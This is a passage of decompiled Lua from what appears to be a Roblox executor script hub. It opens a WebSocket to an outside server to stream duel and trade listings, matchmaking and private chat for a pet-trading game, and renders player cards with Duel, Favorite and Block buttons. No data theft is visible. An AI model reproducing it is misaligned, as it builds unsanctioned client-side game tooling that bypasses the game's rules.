t1.webSocketBlocked = false
t1._wsBlockGeneration = 0
t1.setWebSocketBlocked = function(p179)
	if p179 and not t1.requireFascesAccess() then
		return
	end

	local webSocketBlocked = p179 == true

	if t1.webSocketBlocked == webSocketBlocked then
		return
	end

	t1.webSocketBlocked = webSocketBlocked
	t1._wsBlockGeneration += 1

	if webSocketBlocked then
		if t1.stopAutoSend then
			t1.stopAutoSend(true)
		end

		if t1.stopSpamReloadUntilFixed then
			t1.stopSpamReloadUntilFixed()
		end

		local socketConnection = t1.socketConnection

		t1.socketConnection = nil
		t1.isSocketConnected = false
		t1.isSocketAuthenticated = false

		if socketConnection then
			pcall(function()
				if socketConnection.Close then
					socketConnection:Close()
				elseif socketConnection.close then
					socketConnection:close()
				end
			end)
		end

		updateConnectionStatus(false, "WebSocket blocked", false)
	elseif not t1._unloading then
		t1.reconnectAttempts = 0
		task.spawn(function()
			pcall(t1.connectSocket)
		end)
	end
end
t1.connectSocket = function()
	if t1.webSocketBlocked then
		return false
	end

	local _wsBlockGeneration = t1._wsBlockGeneration or 0

	if t1._unloading then
		return false
	end

	if not WebSocket then
		error("❌ WebSocket not available")

		return false
	end

	if t1.socketConnection then
		pcall(function()
			if t1.socketConnection.Close then
				t1.socketConnection:Close()
			elseif t1.socketConnection.close then
				t1.socketConnection:close()
			end
		end)
		t1.socketConnection = nil
	end

	print("🟡 Connecting to WebSocket...")
	updateConnectionStatus(false, "Connecting...", false)

	local ok, socketConnection = pcall(function()
		return WebSocket.connect("wss://zlhub.net/ws")
	end)

	if not ok or not socketConnection then
		updateConnectionStatus(false, "Connection error", false)
		error("❌ Error connecting to WebSocket")

		return false
	end

	if not t1.webSocketBlocked then
		if _wsBlockGeneration == (t1._wsBlockGeneration or 0) then
			t1.socketConnection = socketConnection
			t1.isSocketConnected = true
			t1.isSocketAuthenticated = false
			print("✅ Connected to WebSocket, starting handshake...")
			updateConnectionStatus(false, "Authenticating...", false)

			if not t1.authenticateSocket() then
				print("❌ Handshake failed, closing connection")
				updateConnectionStatus(false, "Handshake failed", true)
				showNotification("❌ Authentication failed", "Could not autenticar con el servidor", 5, true)
				pcall(function()
					if t1.socketConnection.Close then
						t1.socketConnection:Close()
					elseif t1.socketConnection.close then
						t1.socketConnection:close()
					end
				end)
				t1.isSocketConnected = false
				t1.socketConnection = nil

				return false
			end

			updateConnectionStatus(true)
			task.wait(0.5)

			local json = HttpService:JSONEncode({
				type = "subscribe",
				channels = {
					"duels",
					"trades"
				}
			})

			pcall(function()
				if t1.socketConnection.Send then
					t1.socketConnection:Send(json)
				elseif t1.socketConnection.send then
					t1.socketConnection:send(json)
				end
			end)

			if t1.socketConnection.OnMessage then
				t1.socketConnection.OnMessage:Connect(function(p180)
					local v1028 = p180:gsub("[%z\1-\31]", ""):gsub("^%s*(.-)%s*$", "%1")
					local ok2, result = pcall(function()
						return HttpService:JSONDecode(v1028)
					end)

					if not ok2 or not result then
						return
					end

					if result.type == "handshake_response" then
						if result.success then
							t1.isSocketAuthenticated = true
							updateConnectionStatus(true)
						else
							print("❌ [WS] Handshake failed:", result.error)
							t1.isSocketAuthenticated = false
							updateConnectionStatus(false, "Handshake failed: " .. (result.error or ""), true)
						end

						return
					end

					if result.type == "subscribed" then
						return
					end

					if result.type == "private_message" then
						local v1031 = result.fromUserId == LocalPlayer.UserId
						local toUserId = v1031 and result.toUserId or result.fromUserId
						local Name = v1031 and LocalPlayer.Name or result.fromUsername

						if result.toUserId == LocalPlayer.UserId or v1031 then
							if result.isCard and result.animalData then
								t1.appendChatMessage(toUserId, Name, "", v1031, true, result.animalData)
							else
								t1.appendChatMessage(toUserId, Name, result.text or "", v1031)
							end

							if not v1031 then
								showNotification("💬 " .. Name, result.text or "🎴 Sent you an animal", 5)
								updateChatNotificationsUI()
							end
						end

						return
					end

					if result.type == "matchmaking_status" then
						if result.status == "searching" then
							t1.isMatchmakingActive = true
							t1.matchmakingQueueSize = result.queueSize or 0
							t1.updateMatchmakingButton()
						elseif result.status == "already_in_queue" then
							t1.matchmakingQueueSize = result.queueSize or 0
							t1.updateMatchmakingButton()
						elseif result.status == "left_queue" then
							t1.isMatchmakingActive = false
							t1.matchmakingQueueSize = 0
							t1.updateMatchmakingButton()
						end

						return
					end

					if result.type == "matchmaking_timeout" then
						t1.isMatchmakingActive = false
						t1.matchmakingQueueSize = 0
						t1.updateMatchmakingButton()
						showNotification("⏰ Timeout", result.message or "No opponent found", 3)

						return
					end

					if result.type == "match_found" then
						t1.isMatchmakingActive = false
						t1.matchmakingQueueSize = 0
						t1.updateMatchmakingButton()

						local animal = result.animal or "?"
						local animal2 = result.opponent and result.opponent.animal or "?"

						if result.action == "invite" then
							local opponent = result.opponent

							showNotification("🎯 Match Found!", "🎮 [" .. animal .. "] vs " .. opponent.username .. " [" .. animal2 .. "]", 4)
							task.spawn(function()
								task.wait(0.5)
								t1.sendDuelInvitationOptimized(opponent.userId, opponent.username)
							end)
						elseif result.action == "wait" then
							showNotification("🎯 Match Found!", "🎮 " .. result.opponent.username .. " [" .. animal2 .. "] will invite you", 4)
						end

						return
					end

					if result.type == "new_duel" and result.data then
						if filterData and filterData.enabled and #filterData.whitelist > 0 and not isAnimalInWhitelist(result.data.animal) then
							return
						end

						if t1.isPremiumUsername(result.data.username) then
							t1.rememberPremiumListing(result.data.username)
						end

						local v1037 = false

						for _, pvpListing in ipairs(t1.pvpListings) do
							if pvpListing.id == result.data.id then
								v1037 = true

								break
							end
						end

						if not v1037 then
							table.insert(t1.pvpListings, 1, result.data)

							while #t1.pvpListings > 24 do
								table.remove(t1.pvpListings)
							end

							t1.pvpListings = t1.mergePremiumListings(t1.pvpListings)

							if t1.isPvpFinderOpen and t1.parent11 then
								updatePlayersListIncremental()
							end
						end

						return
					end

					if result.type ~= "new_trade" or not result.data then
						if result.type ~= "error" then
							return
						end

						print("❌ [WS] Server error:", result.error)
						showNotification("❌ Error", result.error, 5, true)

						return
					end

					if filterData and filterData.enabled and #filterData.whitelist > 0 and not isAnimalInWhitelist(result.data.animal) then
						return
					end

					if t1.isPremiumUsername(result.data.username) then
						t1.rememberPremiumListing(result.data.username)
					end

					local v1040 = false

					for _, tradeListing in ipairs(t1.tradeListings) do
						if tradeListing.id == result.data.id then
							v1040 = true

							break
						end
					end

					if not v1040 then
						table.insert(t1.tradeListings, 1, result.data)

						while #t1.tradeListings > 24 do
							table.remove(t1.tradeListings)
						end

						t1.tradeListings = t1.mergePremiumListings(t1.tradeListings)

						if t1.isTradeFinderOpen and t1.parent12 then
							updateTradePlayersListIncremental()
						end
					end
				end)
			end

			if t1.socketConnection.OnClose then
				t1.socketConnection.OnClose:Connect(function()
					print("⚠️ WebSocket closed")
					t1.socketConnection = nil
					t1.isSocketConnected = false
					t1.isSocketAuthenticated = false
					task.spawn(function()
						if t1._unloading and not t1.antiWebSocketEnabled then
							return
						end

						task.wait(t1.antiWebSocketEnabled and 0.35 or 2)

						if t1.antiWebSocketEnabled then
							t1.reconnectAttempts = 0
						end

						attemptReconnect()
					end)
				end)
			end

			if t1.socketConnection.OnError then
				t1.socketConnection.OnError:Connect(function(p181)
					print("❌ WebSocket error:", p181)
					t1.socketConnection = nil
					t1.isSocketConnected = false
					t1.isSocketAuthenticated = false

					if t1.antiWebSocketEnabled then
						task.spawn(function()
							task.wait(0.4)
							t1.reconnectAttempts = 0
							pcall(attemptReconnect)
						end)
					end
				end)
			end

			return true
		end
	end

	pcall(function()
		if socketConnection.Close then
			socketConnection:Close()
		elseif socketConnection.close then
			socketConnection:close()
		end
	end)

	return false
end
t1.createFrame6 = function(p182, p183, p184)
	local Frame = Instance.new("Frame")

	Frame.Name = "PlayerCard_" .. (p182.id or p183)
	Frame.Size = UDim2.new(1, 0, 0, 96)
	Frame.BackgroundColor3 = Color3.fromRGB(62, 62, 74)
	Frame.BackgroundTransparency = 0
	Frame.BorderSizePixel = 0
	Frame.Parent = nil

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 8)
	UICorner.Parent = Frame

	if t1.isPremiumUsername(p182.username) then
		local UIStroke = Instance.new("UIStroke")

		UIStroke.Color = Color3.fromRGB(255, 255, 255)
		UIStroke.Thickness = 2
		UIStroke.Transparency = 0.3
		UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		UIStroke.Parent = Frame

		local UIGradient = Instance.new("UIGradient")

		UIGradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(0, 0, 0)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 255, 255))
		})
		UIGradient.Parent = UIStroke
		task.spawn(function()
			local rotation = 0

			while Frame and Frame.Parent do
				rotation = (rotation + 5) % 360
				UIGradient.Rotation = rotation
				task.wait(0.05)
			end
		end)
	end

	local Frame2 = Instance.new("Frame")

	Frame2.Name = "InfoContainer"
	Frame2.Size = UDim2.new(1, -8, 1, -8)
	Frame2.Position = UDim2.new(0, 4, 0, 4)
	Frame2.BackgroundTransparency = 1
	Frame2.Parent = Frame

	local Frame3 = Instance.new("Frame")

	Frame3.Name = "IconSlot"
	Frame3.Size = UDim2.new(0, 54, 1, 0)
	Frame3.Position = UDim2.new(0, 0, 0, 0)
	Frame3.BackgroundTransparency = 1
	Frame3.Parent = Frame2

	local animalDisplayName = p182.type == "skin" or p182.rarity == "Skin" or p182.animalDisplayName and string.find(p182.animalDisplayName, "(Skin)")
	local animalDisplayName2 = p182.type == "gear" or p182.rarity == "Gear" or p182.animalDisplayName and string.find(p182.animalDisplayName, "(Gear)")
	local t52 = {
		Aquatic = "rbxassetid://100987404805977",
		["Bunny Basket"] = "rbxassetid://103854752453800",
		Candy = "rbxassetid://95295980395057",
		Christmas = "rbxassetid://82581266228221",
		Cursed = "rbxassetid://103442397385310",
		Cyber = "rbxassetid://70704569365791",
		Diamond = "rbxassetid://129081602059395",
		Divine = "rbxassetid://123619895457714",
		Easter = "rbxassetid://101004973484528",
		Galaxy = "rbxassetid://106862562813227",
		Gingerbread = "rbxassetid://85315107374050",
		Gold = "rbxassetid://80252148814852",
		Halloween = "rbxassetid://78069578479722",
		Headless = "rbxassetid://127794717088326",
		["John Pork"] = "rbxassetid://103526057900666",
		Lava = "rbxassetid://97577086368828",
		Lucky = "rbxassetid://99633507283702",
		Meowl = "rbxassetid://106055459107464",
		["Pot of Gold"] = "rbxassetid://104285709377050",
		Radioactive = "rbxassetid://102411245785930",
		Rainbow = "rbxassetid://131742943178952",
		Octo = "rbxassetid://117203223532989",
		Rose = "rbxassetid://87697470314885",
		Skibidi = "rbxassetid://115813831981880",
		Spyder = "rbxassetid://119443420474301",
		Strawberry = "rbxassetid://121254385285365",
		Summer = "rbxassetid://121389162032475",
		Taco = "rbxassetid://109613830616820",
		Valentines = "rbxassetid://72064872429166",
		YinYang = "rbxassetid://123280721293513"
	}

	if animalDisplayName then
		local ImageLabel = Instance.new("ImageLabel")

		ImageLabel.Name = "SkinImage"
		ImageLabel.Size = UDim2.new(1, 0, 1, 0)
		ImageLabel.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
		ImageLabel.BackgroundTransparency = 0.2
		ImageLabel.BorderSizePixel = 1
		ImageLabel.BorderColor3 = Color3.fromRGB(255, 100, 255)
		ImageLabel.ScaleType = Enum.ScaleType.Fit
		ImageLabel.ZIndex = 1091
		ImageLabel.Parent = Frame3

		local UICorner2 = Instance.new("UICorner")

		UICorner2.CornerRadius = UDim.new(0, 6)
		UICorner2.Parent = ImageLabel

		local v1055 = t52[p182.animal or ""]

		if v1055 then
			ImageLabel.Image = v1055
		else
			ImageLabel.Image = "rbxassetid://6031094971"
		end

		local TextLabel = Instance.new("TextLabel")

		TextLabel.Size = UDim2.new(0, 120, 0, 22)
		TextLabel.Position = UDim2.new(0.5, -60, 0, -28)
		TextLabel.Text = "✨ Base Skin"
		TextLabel.TextSize = 9
		TextLabel.TextColor3 = Color3.fromRGB(255, 100, 255)
		TextLabel.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		TextLabel.BackgroundTransparency = 0.2
		TextLabel.BorderSizePixel = 0
		TextLabel.Visible = false
		TextLabel.ZIndex = 3000
		TextLabel.Parent = ImageLabel

		local UICorner3 = Instance.new("UICorner")

		UICorner3.CornerRadius = UDim.new(0, 4)
		UICorner3.Parent = TextLabel
		ImageLabel.MouseEnter:Connect(function()
			TextLabel.Visible = true
		end)
		ImageLabel.MouseLeave:Connect(function()
			TextLabel.Visible = false
		end)
	elseif animalDisplayName2 then
		local ImageLabel = Instance.new("ImageLabel")

		ImageLabel.Name = "GearImage"
		ImageLabel.Size = UDim2.new(1, 0, 1, 0)
		ImageLabel.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
		ImageLabel.BackgroundTransparency = 0.2
		ImageLabel.BorderSizePixel = 1
		ImageLabel.BorderColor3 = Color3.fromRGB(100, 200, 255)
		ImageLabel.ScaleType = Enum.ScaleType.Fit
		ImageLabel.ZIndex = 1001
		ImageLabel.Parent = Frame3

		local UICorner2 = Instance.new("UICorner")

		UICorner2.CornerRadius = UDim.new(0, 6)
		UICorner2.Parent = ImageLabel

		local v1060 = ({
			["Santa's Sleigh"] = "rbxassetid://106575011463424",
			["Cupid's Wings"] = "rbxassetid://125592127726740",
			["Witch's Broom"] = "rbxassetid://118466141203194",
			Waverider = "rbxassetid://125399512921257",
			["Radioactive Airstrike"] = "rbxassetid://73753077277254",
			["Yin Yang Lamp"] = "rbxassetid://106398585307279",
			["Demon's Head"] = "rbxassetid://98312790037177",
			["Lava Blaster"] = "rbxassetid://204508521",
			["Blackhole Bomb"] = "rbxassetid://27295735"
		})[p182.animal or ""]

		if v1060 then
			ImageLabel.Image = v1060
		else
			ImageLabel.Image = "rbxassetid://6031094971"
		end

		local TextLabel = Instance.new("TextLabel")

		TextLabel.Size = UDim2.new(0, 120, 0, 22)
		TextLabel.Position = UDim2.new(0.5, -60, 0, -28)
		TextLabel.Text = "🔧 Gear Item"
		TextLabel.TextSize = 9
		TextLabel.TextColor3 = Color3.fromRGB(100, 200, 255)
		TextLabel.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		TextLabel.BackgroundTransparency = 0.2
		TextLabel.BorderSizePixel = 0
		TextLabel.Visible = false
		TextLabel.ZIndex = 3000
		TextLabel.Parent = ImageLabel

		local UICorner3 = Instance.new("UICorner")

		UICorner3.CornerRadius = UDim.new(0, 4)
		UICorner3.Parent = TextLabel
		ImageLabel.MouseEnter:Connect(function()
			TextLabel.Visible = true
		end)
		ImageLabel.MouseLeave:Connect(function()
			TextLabel.Visible = false
		end)
	else
		local ViewportFrame = Instance.new("ViewportFrame")

		ViewportFrame.Name = "AnimalViewport"
		ViewportFrame.Size = UDim2.new(1, 0, 1, 0)
		ViewportFrame.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
		ViewportFrame.BorderSizePixel = 1
		ViewportFrame.Parent = Frame3
		ViewportFrame.ZIndex = 1050

		local UICorner2 = Instance.new("UICorner")

		UICorner2.CornerRadius = UDim.new(0, 6)
		UICorner2.Parent = ViewportFrame

		local Camera = Instance.new("Camera")

		Camera.FieldOfView = 45
		ViewportFrame.CurrentCamera = Camera
		Camera.Parent = ViewportFrame

		local WorldModel = Instance.new("WorldModel")

		WorldModel.Parent = ViewportFrame
		task.spawn(function()
			local v1067 = tostring(p182.animal)
			local v1068 = t1.BrainrotAssets.getModel(v1067)

			if v1068 then
				local clone = v1068:Clone()
				local mutation = p182.mutation

				if mutation and mutation ~= "None" then
					applyMutationEffects(clone, mutation, v1067)
				end

				if not clone.PrimaryPart then
					local RootPart = clone:FindFirstChild("RootPart", true)

					if RootPart and RootPart:IsA("BasePart") then
						clone.PrimaryPart = RootPart
					end
				end

				if clone.PrimaryPart then
					clone:PivotTo(CFrame.new(0, 0, 0) * CFrame.Angles(0, math.rad(160), 0))

					local _, v1073 = clone:GetBoundingBox()

					Camera.CFrame = CFrame.new(Vector3.new(0, v1073.Y / 2, math.max(v1073.X, v1073.Y, v1073.Z) * 1.6), Vector3.new(0, v1073.Y / 2, 0))

					local v1074 = t1.ReplicatedStorage3:WaitForChild("Animations"):WaitForChild("Animals"):FindFirstChild(v1067)

					if v1074 then
						local Walk = v1074:FindFirstChild("Walk")

						if Walk then
							local AnimationController = clone:FindFirstChildOfClass("AnimationController")

							if AnimationController then
								local Animator = AnimationController:FindFirstChildOfClass("Animator")

								if not Animator then
									Animator = Instance.new("Animator")
									Animator.Parent = AnimationController
								end

								local v1078 = Animator:LoadAnimation(Walk)

								v1078.Looped = true
								v1078:Play()
							end
						end
					end
				end

				clone.Parent = WorldModel
			end
		end)
	end

	local Frame4 = Instance.new("Frame")

	Frame4.Name = "TextInfoContainer"
	Frame4.Size = UDim2.new(1, -140, 1, 0)
	Frame4.Position = UDim2.new(0, 60, 0, 0)
	Frame4.BackgroundTransparency = 1
	Frame4.Parent = Frame2

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.Padding = UDim.new(0, 4)
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
	UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Center
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.Parent = Frame4

	local Frame5 = Instance.new("Frame")

	Frame5.Name = "NameContainer"
	Frame5.Size = UDim2.new(1, 0, 0, 22)
	Frame5.BackgroundTransparency = 1
	Frame5.LayoutOrder = 1
	Frame5.Parent = Frame4

	local UIListLayout2 = Instance.new("UIListLayout")

	UIListLayout2.FillDirection = Enum.FillDirection.Horizontal
	UIListLayout2.Padding = UDim.new(0, 5)
	UIListLayout2.VerticalAlignment = Enum.VerticalAlignment.Center
	UIListLayout2.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout2.Parent = Frame5

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Name = "NameLabel"
	TextLabel.Size = UDim2.new(1, 0, 0, 20)
	TextLabel.BackgroundTransparency = 1
	TextLabel.Text = p182.username or "Unknown"
	TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
	TextLabel.TextSize = 13
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel.TextTruncate = Enum.TextTruncate.AtEnd
	TextLabel.AutomaticSize = Enum.AutomaticSize.None
	TextLabel.LayoutOrder = 1
	TextLabel.ZIndex = 1100
	TextLabel.Parent = Frame5

	if t1.isPremiumUsername(p182.username) then
		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Name = "VIPTag"
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Text = "VIP"
		TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextLabel2.TextSize = 11
		TextLabel2.Font = Enum.Font.GothamBold
		TextLabel2.AutomaticSize = Enum.AutomaticSize.XY
		TextLabel2.LayoutOrder = 2
		TextLabel2.ZIndex = 1000
		TextLabel2.Parent = Frame5

		local UIPadding = Instance.new("UIPadding")

		UIPadding.PaddingLeft = UDim.new(0, 6)
		UIPadding.PaddingRight = UDim.new(0, 6)
		UIPadding.PaddingTop = UDim.new(0, 2)
		UIPadding.PaddingBottom = UDim.new(0, 2)
		UIPadding.Parent = TextLabel2

		local UICorner2 = Instance.new("UICorner")

		UICorner2.CornerRadius = UDim.new(0, 4)
		UICorner2.Parent = TextLabel2

		local UIStroke = Instance.new("UIStroke")

		UIStroke.Thickness = 1.2
		UIStroke.Color = Color3.fromRGB(0, 0, 0)
		UIStroke.Transparency = 0.2
		UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		UIStroke.Parent = TextLabel2
	end

	t1.updatePlayerStatusLabel(TextLabel, p182.username, p182.userId)

	local TextLabel2 = Instance.new("TextLabel")

	TextLabel2.Name = "ItemLabel"
	TextLabel2.Size = UDim2.new(1, 0, 0, 35)
	TextLabel2.BackgroundTransparency = 1

	local animalDisplayName3 = p182.animalDisplayName or p182.animal or "No item"
	local s6 = ""

	if animalDisplayName then
		TextLabel2.Text = " " .. animalDisplayName3
		TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
	else
		s6 = p182.genText or ""
		TextLabel2.Text = (p184 and "📦 " or "🐾 ") .. animalDisplayName3 .. " | " .. s6
		TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
	end

	TextLabel2.TextSize = 12
	TextLabel2.Font = Enum.Font.GothamMedium
	TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel2.TextWrapped = true
	TextLabel2.TextTruncate = Enum.TextTruncate.AtEnd
	TextLabel2.LayoutOrder = 2
	TextLabel2.ZIndex = 1100
	TextLabel2.RichText = false
	TextLabel2.Parent = Frame4

	local Frame6 = Instance.new("Frame")

	Frame6.Name = "TraitsContainer"
	Frame6.Size = UDim2.new(1, 0, 0, 22)
	Frame6.BackgroundTransparency = 1
	Frame6.LayoutOrder = 3
	Frame6.Parent = Frame4

	if animalDisplayName then
		Frame6.Visible = false
	else
		local mutation = p182.mutation

		if mutation and mutation ~= "None" and t1.diamondSettings[mutation] then
			TextLabel2.RichText = true
			TextLabel2.Text = string.format((p184 and "📦 " or "🐾 ") .. "<font color=\"#%s\">%s</font> | %s", t1.diamondSettings[mutation].Color:ToHex(), animalDisplayName3, s6)
		else
			TextLabel2.RichText = false
		end

		local t53 = {}

		if p182.mutation and p182.mutation ~= "None" and p182.mutation ~= "" then
			table.insert(t53, p182.mutation)
		end

		if p182.traits and p182.traits ~= "None" and p182.traits ~= "" then
			for match in string.gmatch(p182.traits, "[^,]+") do
				local match2 = match:match("^%s*(.-)%s*$")

				if match2 ~= "" and match2 ~= p182.mutation then
					table.insert(t53, match2)
				end
			end
		end

		if #t53 > 0 then
			t1.createTraitBadges(t53, Frame6)
		else
			local TextLabel3 = Instance.new("TextLabel")

			TextLabel3.Size = UDim2.new(1, 0, 0, 18)
			TextLabel3.BackgroundTransparency = 1
			TextLabel3.Text = "✨ No traits"
			TextLabel3.TextColor3 = Color3.fromRGB(230, 230, 235)
			TextLabel3.TextSize = 9
			TextLabel3.Font = Enum.Font.Gotham
			TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel3.Parent = Frame6
		end
	end

	local Frame7 = Instance.new("Frame")

	Frame7.Name = "ActionContainer"
	Frame7.Size = UDim2.new(0, 82, 1, 0)
	Frame7.Position = UDim2.new(1, -84, 0, 0)
	Frame7.BackgroundTransparency = 1
	Frame7.ZIndex = 1100
	Frame7.Parent = Frame2

	local TextButton = Instance.new("TextButton")

	TextButton.Name = "SendButton"
	TextButton.Size = UDim2.new(1, 0, 0, 26)
	TextButton.Position = UDim2.new(0, 0, 0, 4)
	TextButton.Text = p184 and "SEND" or "DUEL"
	TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	TextButton.TextSize = 12
	TextButton.Font = Enum.Font.GothamBlack
	TextButton.BackgroundColor3 = p184 and Color3.fromRGB(40, 120, 200) or Color3.fromRGB(0, 115, 165)
	TextButton.BorderSizePixel = 0
	TextButton.AutoButtonColor = true
	TextButton.ZIndex = 1101
	TextButton.Parent = Frame7

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 6)
	UICorner2.Parent = TextButton
	TextButton.MouseButton1Click:Connect(function()
		pcall(function()
			showInvitePopup(p182.username, tonumber(p182.userId), p184)
		end)
	end)

	local TextButton2 = Instance.new("TextButton")

	TextButton2.Name = "FavButton"
	TextButton2.Size = UDim2.new(1, 0, 0, 22)
	TextButton2.Position = UDim2.new(0, 0, 0, 32)

	local isPlayerFavorited = t1.isPlayerFavorited and t1.isPlayerFavorited(p182.username)

	TextButton2.Text = isPlayerFavorited and "★ Fav" or "☆ Fav"
	TextButton2.TextColor3 = Color3.fromRGB(230, 200, 255)
	TextButton2.TextSize = 11
	TextButton2.Font = Enum.Font.GothamBold
	TextButton2.BackgroundColor3 = isPlayerFavorited and Color3.fromRGB(120, 90, 30) or Color3.fromRGB(55, 48, 35)
	TextButton2.BorderSizePixel = 0
	TextButton2.AutoButtonColor = true
	TextButton2.ZIndex = 1101
	TextButton2.Parent = Frame7

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 5)
	UICorner3.Parent = TextButton2
	TextButton2.MouseButton1Click:Connect(function()
		if not p182.username then
			return
		end

		if t1.isPlayerFavorited(p182.username) then
			t1.unfavoritePlayer(p182.username)
			TextButton2.Text = "☆ Fav"
			TextButton2.BackgroundColor3 = Color3.fromRGB(55, 48, 35)
		else
			t1.favoritePlayer(p182.username, p182.userId)
			TextButton2.Text = "★ Fav"
			TextButton2.BackgroundColor3 = Color3.fromRGB(120, 90, 30)
		end
	end)

	local TextButton3 = Instance.new("TextButton")

	TextButton3.Name = "BlockButton"
	TextButton3.Size = UDim2.new(1, 0, 0, 22)
	TextButton3.Position = UDim2.new(0, 0, 0, 56)
	TextButton3.Text = "🚫 Block"
	TextButton3.TextColor3 = Color3.fromRGB(255, 220, 220)
	TextButton3.TextSize = 11
	TextButton3.Font = Enum.Font.GothamBold
	TextButton3.BackgroundColor3 = Color3.fromRGB(90, 30, 35)
	TextButton3.BorderSizePixel = 0
	TextButton3.AutoButtonColor = true
	TextButton3.ZIndex = 1101
	TextButton3.Parent = Frame7

	local UICorner4 = Instance.new("UICorner")

	UICorner4.CornerRadius = UDim.new(0, 5)
	UICorner4.Parent = TextButton3
	TextButton3.MouseButton1Click:Connect(function()
		if p182.username then
			t1.blockPlayer(p182.username)
		end
	end)
	task.spawn(function()
		local v1105 = tostring(p182.animal)
		local v1106 = t1.BrainrotAssets.getModel(v1105)
		local Camera = Instance.new("Camera")

		if v1106 then
			local clone = v1106:Clone()
			local mutation = p182.mutation

			if mutation and mutation ~= "None" then
				applyMutationEffects(clone, mutation, v1105)
			end

			if not clone.PrimaryPart then
				local RootPart = clone:FindFirstChild("RootPart", true)

				if RootPart and RootPart:IsA("BasePart") then
					clone.PrimaryPart = RootPart
				end
			end

			if clone.PrimaryPart then
				clone:PivotTo(CFrame.new(0, 0, 0) * CFrame.Angles(0, math.rad(160), 0))

				local _, v1112 = clone:GetBoundingBox()

				Camera.CFrame = CFrame.new(Vector3.new(0, v1112.Y / 2, math.max(v1112.X, v1112.Y, v1112.Z) * 1.6), Vector3.new(0, v1112.Y / 2, 0))

				local v1113 = t1.ReplicatedStorage3:WaitForChild("Animations"):WaitForChild("Animals"):FindFirstChild(v1105)

				if v1113 then
					local Walk = v1113:FindFirstChild("Walk")

					if Walk then
						local AnimationController = clone:FindFirstChildOfClass("AnimationController")

						if AnimationController then
							local Animator = AnimationController:FindFirstChildOfClass("Animator")

							if not Animator then
								Animator = Instance.new("Animator")
								Animator.Parent = AnimationController
							end

							local v1117 = Animator:LoadAnimation(Walk)

							v1117.Looped = true
							v1117:Play()
						end
					end
				end
			end

			clone.Parent = worldModel
		end
	end)

	return Frame
end
updatePlayersListIncremental = function()
	if t1.isInterfacePaused then
		return
	end

	local PlayersScrollingFrame = t1.parent11 and t1.parent11:FindFirstChild("PlayersScrollingFrame", true)

	if not PlayersScrollingFrame then
		return
	end

	local pvpListings = t1.pvpListings or {}
	local t54 = {}

	for _, child in ipairs(PlayersScrollingFrame:GetChildren()) do
		if child:IsA("Frame") then
			if not child.Name:match("^PlayerCard_") then
				if not child.Name:match("^Card_") then
					continue
				end
			end

			local attribute = child:GetAttribute("ItemId")

			if attribute then
				t54[attribute] = child
			else
				child:Destroy()
			end
		end
	end

	for i, pvpListing in ipairs(pvpListings) do
		if t1.isPlayerBlocked and t1.isPlayerBlocked(pvpListing.username) then
			if t54[pvpListing.id] then
				t54[pvpListing.id]:Destroy()
				t54[pvpListing.id] = nil
			end
		else
			if t1.showOwnPosts == false then
				local username = pvpListing.username and string.lower(tostring(pvpListing.username))

				if username and username == string.lower(LocalPlayer.Name) then
					if not t54[pvpListing.id] then
						continue
					end

					t54[pvpListing.id]:Destroy()
					t54[pvpListing.id] = nil

					continue
				end
			end

			if t54[pvpListing.id] then
				t54[pvpListing.id].LayoutOrder = i
			else
				local v1127 = t1.createFrame6(pvpListing, i, false)

				v1127:SetAttribute("ItemId", pvpListing.id)
				v1127.Name = "PlayerCard_" .. pvpListing.id
				v1127.LayoutOrder = i
				v1127.ZIndex = 1020
				v1127.BackgroundColor3 = Color3.fromRGB(22, 21, 18)
				v1127.BackgroundTransparency = 0

				local UIStroke = Instance.new("UIStroke")

				UIStroke.Color = Color3.fromRGB(0, 210, 255)
				UIStroke.Thickness = 1.2
				UIStroke.Transparency = 0.35
				UIStroke.Parent = v1127

				for _, descendant in ipairs(v1127:GetDescendants()) do
					if descendant:IsA("TextLabel") then
						descendant.TextColor3 = Color3.fromRGB(255, 255, 255)
						descendant.TextTransparency = 0
					elseif descendant:IsA("TextButton") and descendant.Name == "SendButton" then
						descendant.Text = "SEND"
						descendant.TextColor3 = Color3.fromRGB(255, 255, 255)
						descendant.BackgroundColor3 = Color3.fromRGB(0, 115, 165)
						descendant.Visible = true
						descendant.ZIndex = 1101
					end
				end

				v1127.Parent = PlayersScrollingFrame
			end
		end
	end

	for k, v in pairs(t54) do
		local v1133 = false

		for _, pvpListing in ipairs(pvpListings) do
			if pvpListing.id == k then
				v1133 = true

				break
			end
		end

		if not v1133 then
			v:Destroy()
		end
	end

	local t55 = {}

	for _, child in ipairs(PlayersScrollingFrame:GetChildren()) do
		if child:IsA("Frame") and child:GetAttribute("ItemId") then
			table.insert(t55, child)
		end
	end

	table.sort(t55, function(p185, p186)
		local LayoutOrder = p185.LayoutOrder or 999

		return LayoutOrder < (p186.LayoutOrder or 999)
	end)

	for i, v in ipairs(t55) do
